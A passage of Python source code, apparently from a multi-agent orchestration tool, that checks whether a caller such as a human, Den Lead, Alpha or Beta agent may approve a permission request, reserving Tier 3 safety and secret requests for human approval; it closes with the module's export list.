    tier = str(caller_d.get("tier") or "").strip().lower()
    kind = str(caller_d.get("kind") or "").strip().lower()

    if kind == "unauthenticated" or tier == "unauthenticated":
        return (False, "human_auth_required", "Human session token or authenticated agent Bearer token required")
    if caller_d.get("authenticated") is False:
        return (False, "human_auth_required", "Authenticated caller required to approve or modify permissions")

    if tier == "pup":
        return (False, "pup_approval_denied", "Pups cannot approve or deny permission requests")
    if kind == "human" or tier == "human":
        return (True, "ok", "")

    entry_tier = entry.get("permission_tier")
    try:
        entry_tier = int(entry_tier)
    except (TypeError, ValueError):
        entry_tier = None
    is_tier3 = bool(
        entry.get("human_only")
        or entry_tier == 3
        or entry.get("protected_blocked")
        or entry.get("is_safety_check")
    )
    if is_tier3 and str(action or "").strip().lower() in ("allow_once", "allow_for_project", "allow_save"):
        return (
            False,
            "human_approval_required",
            "Tier 3 safety/secret/out-of-fence requests require Human/CEO approval",
        )

    if tier == "den_lead":
        if caller_d.get("can_solve_alpha_permissions") is False:
            return (
                False,
                "den_lead_permission_solver_disabled",
                "Den Lead cross-project permission solving is disabled",
            )
        if isinstance(project, dict):
            delegation = project.get("permission_delegation")
            if not isinstance(delegation, dict):
                delegation = {}
            mode = str(delegation.get("mode") or "beta_delegated").strip().lower()
            if mode == "human_only":
                return (False, "human_approval_required", "Project permission delegation is set to human_only")
        return (True, "ok", "")

    if not isinstance(project, dict) or str(caller_d.get("project_id") or "") != str(project.get("id") or ""):
        return (False, "cross_project_denied", "Approver does not belong to the target thread's project")

    delegation = project.get("permission_delegation")
    if not isinstance(delegation, dict):
        delegation = {}
    mode = str(delegation.get("mode") or "beta_delegated").strip().lower()
    if mode == "human_only":
        return (False, "human_approval_required", "Project permission delegation is set to human_only")
    if mode == "alpha_auto" and tier != "alpha":
        return (False, "alpha_approval_required", "Only Project Alpha or Human may approve in alpha_auto mode")
    if mode == "beta_delegated" and tier == "beta":
        delegated = delegation.get("delegated_betas", "all_project_betas")
        if delegated != "all_project_betas":
            if isinstance(delegated, (list, tuple, set)):
                allowed = {str(a).strip() for a in delegated if str(a).strip()}
            else:
                allowed = {str(delegated).strip()} if str(delegated).strip() else set()
            if str(caller_d.get("thread_id") or "").strip() not in allowed:
                return (
                    False,
                    "beta_not_delegated",
                    "This Beta thread is not in project.permission_delegation.delegated_betas",
                )
    return (True, "ok", "")


__all__ = [
    "AGY_USER_SETTINGS_PATH",
    "ALLOWED_PERMISSION_MODES",
    "CLAUDE_CLI_PERMISSION_MODES",
    "CLAUDE_USER_SETTINGS_PATH",
    "DEFAULT_GATE0_MODE",
    "GATE0_HOOK_FILENAME",
    "GATE0_MODE_AUTONOMOUS_IN_FENCE",
    "GATE0_MODE_STRICT_ALLOWLIST",
    "MAX_DIR_LEN",
    "MAX_PROJECT_PERMISSION_AUDIT",
    "MAX_RULE_LEN",
    "PROJECT_PERMISSIONS_SCHEMA_VERSION",
    "PROJECT_PERMISSION_PRESETS",
    "PROTECTED_DENY_PATTERNS",
    "VALID_GATE0_MODES",
    "VALID_SCOPES",
    "VALID_TARGETS",
    "add_permission",
    "add_project_permission_rule",
    "build_gate0_hook_config",
    "build_isolated_gate0_settings",
    "build_merged_permissions_settings",
    "can_agent_approve_project_request",
    "evaluate_project_path_fence",
    "evaluate_project_permission",
    "get_effective_additional_dirs",
    "get_permissions_fingerprint",
    "get_permissions_snapshot",
    "is_permission_denial_text",
    "is_protected_secret_target",
    "is_read_only_shared_skills_or_memory_target",
    "is_tier3_escalation",
    "load_project_permissions",
    "normalize_claude_cli_permission_mode",
    "project_permissions_path",
    "record_project_permission_audit",
    "remove_permission",
    "resolve_gate0_hook_path",
    "resolve_project_gate0_mode",
    "revoke_project_permission_rule",
    "strip_ansi",
    "suggest_denial_fix",
    "validate_directory",
    "validate_rule",
    "write_gate0_fallback_policy",
    "write_isolated_gate0_settings",
    "write_temp_permissions_settings",
]
